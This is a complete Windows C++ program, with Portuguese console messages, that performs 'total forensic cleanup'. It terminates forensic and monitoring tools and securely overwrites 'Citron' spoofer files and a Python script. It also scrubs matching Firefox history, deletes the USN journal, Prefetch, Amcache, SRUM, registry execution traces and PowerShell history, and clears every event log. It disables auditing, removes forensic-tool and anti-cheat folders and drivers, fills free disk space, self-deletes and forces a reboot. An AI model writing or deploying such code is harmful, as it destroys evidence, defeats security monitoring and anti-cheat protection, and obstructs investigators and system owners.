#define _CRT_SECURE_NO_WARNINGS
#define NOMINMAX
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <shellapi.h>
#include <shlobj.h>
#include <winevt.h>
#include <winioctl.h>
#include <tlhelp32.h>
#include <winreg.h>
#include <vector>
#include <string>
#include <thread>
#include <atomic>
#include <chrono>
#include <random>
#include <filesystem>
#include <cstdio>
#include <cstring>
#include <algorithm>
#pragma comment(lib,"advapi32.lib")
#pragma comment(lib,"shell32.lib")
#pragma comment(lib,"wevtapi.lib")
#pragma comment(lib,"ole32.lib")
#pragma comment(lib,"user32.lib")
namespace fs=std::filesystem;
static std::atomic<bool> g_stop{false};
static std::wstring g_dir;

static bool IsAdmin(){BOOL r=FALSE;SID_IDENTIFIER_AUTHORITY a=SECURITY_NT_AUTHORITY;PSID s=nullptr;if(AllocateAndInitializeSid(&a,2,SECURITY_BUILTIN_DOMAIN_RID,DOMAIN_ALIAS_RID_ADMINS,0,0,0,0,0,0,&s)){CheckTokenMembership(nullptr,s,&r);FreeSid(s);}return r!=FALSE;}
static std::string U8(const std::wstring& w){int n=WideCharToMultiByte(CP_UTF8,0,w.c_str(),-1,nullptr,0,nullptr,nullptr);std::string s(n>0?n-1:0,'\0');if(n>0)WideCharToMultiByte(CP_UTF8,0,w.c_str(),-1,s.data(),n,nullptr,nullptr);return s;}
static void Run(const wchar_t* c,DWORD t){STARTUPINFOW si{};si.cb=sizeof(si);si.dwFlags=STARTF_USESHOWWINDOW;si.wShowWindow=SW_HIDE;PROCESS_INFORMATION pi{};std::wstring x=c;if(CreateProcessW(nullptr,x.data(),nullptr,nullptr,FALSE,CREATE_NO_WINDOW,nullptr,nullptr,&si,&pi)){WaitForSingleObject(pi.hProcess,t);CloseHandle(pi.hProcess);CloseHandle(pi.hThread);}}
static void KillOne(const wchar_t* n){HANDLE s=CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS,0);if(s==INVALID_HANDLE_VALUE)return;PROCESSENTRY32W e{};e.dwSize=sizeof(e);if(Process32FirstW(s,&e))do{if(_wcsicmp(e.szExeFile,n)==0){HANDLE h=OpenProcess(PROCESS_TERMINATE,FALSE,e.th32ProcessID);if(h){TerminateProcess(h,1);CloseHandle(h);}}}while(Process32NextW(s,&e));CloseHandle(s);}
static void KillTargets(){const wchar_t* l[]={L"CitronSpoofer.exe",L"CitronV2.exe",L"CitronLite.exe",L"FTKImager.exe",L"FTKImagerLite.exe",L"EnCase.exe",L"Autopsy64.exe",L"Autopsy.exe",L"volatility.exe",L"vol.exe",L"DumpIt.exe",L"winpmem.exe",L"MagnetRAMCapture.exe",L"Belkasoft.exe",L"X-WaysForensics.exe",L"WinHex.exe",L"ProcessHacker.exe",L"procexp64.exe",L"procexp.exe",L"SystemInformer.exe",L"Autoruns64.exe",L"autoruns.exe",L"TCPView.exe",L"Wireshark.exe",L"tshark.exe",L"dumpcap.exe",L"Fiddler.exe",L"mitmproxy.exe",L"HxD.exe",L"010Editor.exe",L"regshot.exe",L"RegScanner.exe"};for(auto*k:l)KillOne(k);Run(L"wmic process where \"name='pythonw.exe' and commandline like '%downloads_win_fcf%'\" call terminate",5000);Run(L"wmic process where \"name='python.exe' and commandline like '%downloads_win_fcf%'\" call terminate",5000);}
static bool DelFile(const std::wstring& p){SetFileAttributesW(p.c_str(),FILE_ATTRIBUTE_NORMAL);HANDLE h=CreateFileW(p.c_str(),GENERIC_READ|GENERIC_WRITE,FILE_SHARE_READ|FILE_SHARE_WRITE|FILE_SHARE_DELETE,nullptr,OPEN_EXISTING,FILE_ATTRIBUTE_NORMAL,nullptr);if(h!=INVALID_HANDLE_VALUE){LARGE_INTEGER sz{};if(GetFileSizeEx(h,&sz)&&sz.QuadPart>0){const DWORD C=65536;std::vector<BYTE> b(C);std::mt19937_64 r((uint64_t)GetTickCount64()^(uint64_t)(uintptr_t)&b);LONGLONG rem=sz.QuadPart;while(rem>0){DWORD tw=(DWORD)(rem<C?rem:C);for(DWORD i=0;i<tw;i+=8){uint64_t v=r();DWORD n=(tw-i>=8)?8:(tw-i);memcpy(b.data()+i,&v,n);}DWORD w=0;if(!WriteFile(h,b.data(),tw,&w,nullptr))break;rem-=w;}FlushFileBuffers(h);}CloseHandle(h);}if(DeleteFileW(p.c_str()))return true;if(MoveFileExW(p.c_str(),nullptr,MOVEFILE_DELAY_UNTIL_REBOOT))return true;return false;}
static void DelGlob(const std::wstring& d,const wchar_t* pat){WIN32_FIND_DATAW fd{};std::wstring f=d+pat;HANDLE h=FindFirstFileW(f.c_str(),&fd);if(h!=INVALID_HANDLE_VALUE){do{if(fd.dwFileAttributes&FILE_ATTRIBUTE_DIRECTORY)continue;std::wstring p=d+fd.cFileName;SetFileAttributesW(p.c_str(),FILE_ATTRIBUTE_NORMAL);DeleteFileW(p.c_str());}while(FindNextFileW(h,&fd));FindClose(h);}}
static void DelDir(const std::wstring& p){std::error_code ec;fs::remove_all(p,ec);}
static void DelUsn(const wchar_t* drv){std::wstring v=L"\\\\.\\";v+=drv;v+=L":";HANDLE h=CreateFileW(v.c_str(),GENERIC_READ|GENERIC_WRITE,FILE_SHARE_READ|FILE_SHARE_WRITE,nullptr,OPEN_EXISTING,0,nullptr);if(h!=INVALID_HANDLE_VALUE){USN_JOURNAL_DATA_V0 q{};DWORD b=0;if(DeviceIoControl(h,FSCTL_QUERY_USN_JOURNAL,nullptr,0,&q,sizeof(q),&b,nullptr)){DELETE_USN_JOURNAL_DATA dj{};dj.UsnJournalID=q.UsnJournalID;dj.DeleteFlags=USN_DELETE_FLAG_DELETE;DeviceIoControl(h,FSCTL_DELETE_USN_JOURNAL,&dj,sizeof(dj),nullptr,0,&b,nullptr);}CloseHandle(h);}std::wstring c=L"fsutil usn deletejournal /d ";c+=drv;c+=L":";Run(c.c_str(),15000);}
static void Svc(const wchar_t* n,bool start){SC_HANDLE scm=OpenSCManagerW(nullptr,nullptr,SC_MANAGER_CONNECT);if(!scm)return;SC_HANDLE s=OpenServiceW(scm,n,start?SERVICE_START:(SERVICE_STOP|SERVICE_QUERY_STATUS));if(s){if(start)StartServiceW(s,0,nullptr);else{SERVICE_STATUS ss{};ControlService(s,SERVICE_CONTROL_STOP,&ss);}CloseServiceHandle(s);}CloseServiceHandle(scm);}
static void ClearLogs(){EVT_HANDLE e=EvtOpenChannelEnum(nullptr,0);if(!e)return;std::vector<std::wstring> ch;DWORD bs=512,u=0;std::vector<wchar_t> b(bs);while(true){if(EvtNextChannelPath(e,bs,b.data(),&u))ch.emplace_back(b.data());else{DWORD er=GetLastError();if(er==ERROR_INSUFFICIENT_BUFFER){bs=u+64;b.resize(bs);continue;}break;}}EvtClose(e);int nt=(int)std::min<unsigned>(8,std::max<unsigned>(1,std::thread::hardware_concurrency()));std::atomic<size_t> i{0};std::vector<std::thread> ts;for(int t=0;t<nt;t++)ts.emplace_back([&](){while(!g_stop){size_t k=i.fetch_add(1);if(k>=ch.size())break;EvtClearLog(nullptr,ch[k].c_str(),nullptr,0);}});for(auto&t:ts)t.join();}
static void FastFill(int sec){wchar_t tp[MAX_PATH]{};GetTempPathW(MAX_PATH,tp);std::wstring td=tp;ULARGE_INTEGER fb{};GetDiskFreeSpaceExW(td.c_str(),&fb,nullptr,nullptr);int nt=(int)std::min<unsigned>(8,std::max<unsigned>(1,std::thread::hardware_concurrency()));LONGLONG per=(LONGLONG)(fb.QuadPart*8/10)/nt;if(per<=0)return;g_stop=false;std::atomic<int> act{nt};std::vector<std::thread> ts;for(int i=0;i<nt;i++)ts.emplace_back([&,i](){std::wstring fn=td+L"fill"+std::to_wstring(i)+L".bin";HANDLE h=CreateFileW(fn.c_str(),GENERIC_WRITE,0,nullptr,CREATE_ALWAYS,FILE_ATTRIBUTE_TEMPORARY|FILE_FLAG_SEQUENTIAL_SCAN,nullptr);if(h==INVALID_HANDLE_VALUE){act--;return;}const DWORD C=1<<20;std::vector<BYTE> b(C);std::mt19937_64 r((uint64_t)GetTickCount64()^(uint64_t)i);for(DWORD j=0;j<C;j+=8){uint64_t v=r();DWORD n=(C-j>=8)?8:(C-j);memcpy(b.data()+j,&v,n);}LONGLONG rem=per;while(!g_stop&&rem>0){DWORD w=0;if(!WriteFile(h,b.data(),C,&w,nullptr))break;rem-=w;}CloseHandle(h);DeleteFileW(fn.c_str());act--;});auto st=std::chrono::steady_clock::now();while(act>0){if(std::chrono::steady_clock::now()-st>=std::chrono::seconds(sec)){g_stop=true;break;}std::this_thread::sleep_for(std::chrono::milliseconds(200));}g_stop=true;for(auto&t:ts)t.join();}
static bool ShutPriv(){HANDLE h=nullptr;if(!OpenProcessToken(GetCurrentProcess(),TOKEN_ADJUST_PRIVILEGES|TOKEN_QUERY,&h))return false;LUID l{};if(!LookupPrivilegeValueW(nullptr,L"SeShutdownPrivilege",&l)){CloseHandle(h);return false;}TOKEN_PRIVILEGES tp{};tp.PrivilegeCount=1;tp.Privileges[0].Luid=l;tp.Privileges[0].Attributes=SE_PRIVILEGE_ENABLED;BOOL ok=AdjustTokenPrivileges(h,FALSE,&tp,sizeof(tp),nullptr,nullptr);CloseHandle(h);return ok&&GetLastError()==ERROR_SUCCESS;}
static void DelTargets(){const wchar_t* t[]={L"CitronSpoofer.exe",L"CitronV2.exe",L"CitronLite.exe",L"downloads_win_fcf.pyw"};std::vector<std::wstring> roots;if(!g_dir.empty())roots.push_back(g_dir);wchar_t cwd[MAX_PATH]{};if(GetCurrentDirectoryW(MAX_PATH,cwd))roots.push_back(std::wstring(cwd)+L"\\");wchar_t pr[MAX_PATH]{};if(SHGetFolderPathW(nullptr,CSIDL_PROFILE,nullptr,0,pr)==S_OK){std::wstring p=pr;roots.push_back(p+L"\\Desktop\\");roots.push_back(p+L"\\Downloads\\");roots.push_back(p+L"\\Documents\\");roots.push_back(p+L"\\Imagens\\");roots.push_back(p+L"\\Pictures\\");roots.push_back(p);}int rm=0;for(auto*x:t){bool done=false;for(auto&r:roots){std::wstring d=r+L"\\"+x;if(GetFileAttributesW(d.c_str())!=INVALID_FILE_ATTRIBUTES){for(int a=0;a<3&&!done;a++){if(DelFile(d)){rm++;done=true;}else Sleep(400);}}if(done)break;}if(done)continue;for(auto&r:roots){std::error_code ec;if(!fs::exists(r,ec))continue;for(fs::recursive_directory_iterator it(r,fs::directory_options::skip_permission_denied,ec),end;it!=end&&!ec;it.increment(ec)){if(_wcsicmp(it->path().filename().c_str(),x)==0){std::wstring p=it->path().wstring();for(int a=0;a<3;a++){if(DelFile(p)){rm++;done=true;break;}Sleep(400);}if(done)break;}}if(done)break;}}fwprintf(stdout,L"[OK] Alvos: %d/4\n",rm);}

typedef int(__cdecl* sq_open)(const char*,void**,int,const char*);
typedef int(__cdecl* sq_exec)(void*,const char*,void*,void*,char**);
typedef int(__cdecl* sq_close)(void*);
static void SqliteFiltered(const std::wstring& dbPath,const char* const* sqls,int n){if(GetFileAttributesW(dbPath.c_str())==INVALID_FILE_ATTRIBUTES)return;HMODULE m=LoadLibraryW(L"winsqlite3.dll");if(!m)return;auto op=(sq_open)GetProcAddress(m,"sqlite3_open_v2");auto ex=(sq_exec)GetProcAddress(m,"sqlite3_exec");auto cl=(sq_close)GetProcAddress(m,"sqlite3_close");if(!op||!ex||!cl){FreeLibrary(m);return;}std::string u8=U8(dbPath);void* db=nullptr;if(op(u8.c_str(),&db,2,nullptr)!=0){KillOne(L"firefox.exe");Sleep(800);if(op(u8.c_str(),&db,2,nullptr)!=0){FreeLibrary(m);return;}}for(int i=0;i<n;i++)ex(db,sqls[i],nullptr,nullptr,nullptr);cl(db);FreeLibrary(m);}
static void CleanFirefoxAndZips(){wchar_t app[MAX_PATH]{};if(SHGetFolderPathW(nullptr,CSIDL_APPDATA,nullptr,0,app)!=S_OK)return;std::wstring base=std::wstring(app)+L"\\Mozilla\\Firefox\\Profiles";std::error_code ec;if(!fs::exists(base,ec))return;for(auto& e:fs::directory_iterator(base,ec)){if(!e.is_directory())continue;std::wstring prof=e.path().wstring()+L"\\";const char* places[]={"DELETE FROM moz_annos WHERE content LIKE '%StateRepo-windows%' OR content LIKE '%staterepo%';","DELETE FROM moz_historyvisits WHERE place_id IN (SELECT id FROM moz_places WHERE url LIKE '%staterepo%' OR url LIKE '%StateRepo-windows%' OR url LIKE '%blob.core.windows.net%');","DELETE FROM moz_bookmarks WHERE fk IN (SELECT id FROM moz_places WHERE url LIKE '%staterepo%' OR url LIKE '%blob.core.windows.net%');","DELETE FROM moz_places WHERE url LIKE '%staterepo%' OR url LIKE '%StateRepo-windows%' OR url LIKE '%blob.core.windows.net%';"};SqliteFiltered(prof+L"places.sqlite",places,4);const char* fh[]={"DELETE FROM moz_formhistory WHERE value LIKE '%StateRepo%' OR value LIKE '%staterepo%';"};SqliteFiltered(prof+L"formhistory.sqlite",fh,1);}wchar_t pr[MAX_PATH]{};if(SHGetFolderPathW(nullptr,CSIDL_PROFILE,nullptr,0,pr)==S_OK){std::wstring p=pr;for(auto& d:{p+L"\\Downloads\\",p+L"\\Desktop\\",g_dir})DelGlob(d,L"StateRepo-windows*.zip");}fwprintf(stdout,L"[OK] Firefox/zips StateRepo limpos\n");}

int wmain(int argc,wchar_t** argv){if(!IsAdmin()){fwprintf(stderr,L"[!] Rode como Administrador.\n");return 1;}bool noReboot=false;for(int i=1;i<argc;i++)if(wcscmp(argv[i],L"--no-reboot")==0)noReboot=true;{wchar_t self[MAX_PATH]{};if(GetModuleFileNameW(nullptr,self,MAX_PATH)){g_dir=self;auto pos=g_dir.find_last_of(L"\\/");if(pos!=std::wstring::npos)g_dir=g_dir.substr(0,pos+1);}}
fwprintf(stdout,L"[*] Limpeza Forense Total\n\n");
KillTargets();
DelTargets();
CleanFirefoxAndZips();
DelUsn(L"C");
DelGlob(L"C:\\Windows\\Prefetch\\",L"*.pf");
RegDeleteTreeW(HKEY_CURRENT_USER,L"Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU");
RegDeleteTreeW(HKEY_CURRENT_USER,L"Software\\Classes\\Local Settings\\Software\\Microsoft\\Windows\\Shell\\MuiCache");
RegDeleteTreeW(HKEY_CURRENT_USER,L"Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\UserAssist");
RegDeleteTreeW(HKEY_LOCAL_MACHINE,L"SYSTEM\\CurrentControlSet\\Control\\Session Manager\\AppCompatCache");
RegDeleteTreeW(HKEY_CURRENT_USER,L"Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\ComDlg32\\OpenSavePidlMRU");
RegDeleteTreeW(HKEY_CURRENT_USER,L"Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\ComDlg32\\LastVisitedPidlMRU");
RegDeleteTreeW(HKEY_LOCAL_MACHINE,L"SYSTEM\\CurrentControlSet\\Services\\bam\\State\\UserSettings");
RegDeleteTreeW(HKEY_LOCAL_MACHINE,L"SYSTEM\\CurrentControlSet\\Services\\dam\\State\\UserSettings");
Run(L"ipconfig.exe /flushdns",10000);
SHEmptyRecycleBinW(nullptr,nullptr,SHERB_NOCONFIRMATION|SHERB_NOPROGRESSUI|SHERB_NOSOUND);
Svc(L"DPS",false);DeleteFileW(L"C:\\Windows\\System32\\SRU\\SRUDB.dat");Svc(L"DPS",true);
DelGlob(L"C:\\Windows\\AppCompat\\Programs\\",L"Amcache.hve*");
DelGlob(L"C:\\ProgramData\\Microsoft\\Search\\Data\\Applications\\Windows\\",L"Windows.edb");
DelGlob(L"C:\\ProgramData\\Microsoft\\Search\\Data\\Applications\\Windows\\",L"*.log");
DelDir(L"C:\\ProgramData\\Microsoft\\Windows\\WER\\ReportArchive");
DelDir(L"C:\\ProgramData\\Microsoft\\Windows\\WER\\ReportQueue");
DelDir(L"C:\\ProgramData\\Microsoft\\RAC\\PublishedData");
DelDir(L"C:\\ProgramData\\Microsoft\\RAC\\StateData");
{wchar_t la[MAX_PATH]{};SHGetFolderPathW(nullptr,CSIDL_LOCAL_APPDATA,nullptr,0,la);std::wstring b=std::wstring(la)+L"\\ConnectedDevicesPlatform\\";std::error_code ec;if(fs::exists(b,ec))for(auto&e:fs::directory_iterator(b,ec))if(e.is_directory(ec))DelGlob(e.path().wstring()+L"\\",L"ActivitiesCache.db*");}
{wchar_t ap[MAX_PATH]{};SHGetFolderPathW(nullptr,CSIDL_APPDATA,nullptr,0,ap);DeleteFileW((std::wstring(ap)+L"\\Microsoft\\Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt").c_str());}
DelGlob(L"C:\\Windows\\System32\\LogFiles\\WMI\\",L"*.etl");
DelGlob(L"C:\\Windows\\System32\\LogFiles\\Firewall\\",L"*.log");
DelGlob(L"C:\\ProgramData\\Microsoft\\Windows\\WDI\\",L"*.etl");
DelGlob(L"C:\\Windows\\System32\\Tasks\\",L"*Citron*");
const wchar_t* dirs[]={L"C:\\FTK",L"C:\\EnCase",L"C:\\Autopsy",L"C:\\Program Files\\Autopsy",L"C:\\Program Files\\AccessData",L"C:\\Program Files\\Guidance Software",L"C:\\Program Files\\Magnet Forensics",L"C:\\Program Files\\Belkasoft",L"C:\\Program Files\\X-Ways",L"C:\\Program Files\\Wireshark",L"C:\\ProgramData\\FTK",L"C:\\ProgramData\\EnCase",L"C:\\ProgramData\\Autopsy",L"C:\\ProgramData\\AccessData",L"C:\\ProgramData\\Magnet Forensics",L"C:\\ProgramData\\Belkasoft",L"C:\\ProgramData\\Wireshark",L"C:\\ProgramData\\EasyAntiCheat",L"C:\\ProgramData\\Riot Games\\Vanguard",L"C:\\Program Files (x86)\\EasyAntiCheat",L"C:\\Program Files\\Riot Vanguard",L"C:\\ProgramData\\BattlEye"};for(auto*d:dirs)DelDir(d);
DelGlob(L"C:\\Windows\\System32\\drivers\\",L"EasyAntiCheat*.sys");DelGlob(L"C:\\Windows\\System32\\drivers\\",L"vgk*.sys");DelGlob(L"C:\\Windows\\System32\\drivers\\",L"BEDaisy.sys");
{wchar_t tp[MAX_PATH]{};GetTempPathW(MAX_PATH,tp);std::wstring td=tp;for(auto*p:{L"*forensic*",L"*FTK*",L"*EnCase*",L"*Autopsy*",L"*Volatility*",L"*Magnet*"})DelGlob(td,p);}
ClearLogs();
Run(L"auditpol.exe /set /category:* /success:disable /failure:disable",15000);
fwprintf(stdout,L"[*] Fast fill 45s...\n");
FastFill(45);
{wchar_t self[MAX_PATH]{};GetModuleFileNameW(nullptr,self,MAX_PATH);MoveFileExW(self,nullptr,MOVEFILE_DELAY_UNTIL_REBOOT);}
if(!noReboot){ShutPriv();ExitWindowsEx(EWX_REBOOT|EWX_FORCEIFHUNG,0);}return 0;}
